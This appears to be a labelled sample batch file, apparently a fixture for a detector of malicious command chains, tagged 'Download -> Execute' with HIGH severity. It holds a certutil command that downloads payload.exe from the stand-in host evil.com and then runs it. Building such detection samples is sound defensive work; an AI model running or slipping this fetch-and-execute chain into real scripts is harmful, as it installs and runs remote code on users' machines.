// Malicious: Download -> Execute chain
// Chain: certutil download -> execute (HIGH)

@echo off
certutil -urlcache -split -f http://evil.com/payload.exe %TEMP%\payload.exe
%TEMP%\payload.exe